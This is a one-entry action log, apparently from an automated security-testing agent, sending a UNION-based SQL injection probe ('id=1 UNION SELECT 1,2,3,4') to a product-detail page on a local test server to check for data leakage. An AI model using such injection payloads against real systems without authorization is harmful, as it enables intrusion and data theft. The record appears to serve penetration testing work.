# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, observe if UNION-based SQL injection on id parameter returns different response or leaks data","directly_call_identifier":"probe_sku_product_detail_sqli_union","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"id=1+UNION+SELECT+1%2C2%2C3%2C4","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_product_detail.php"}}
```

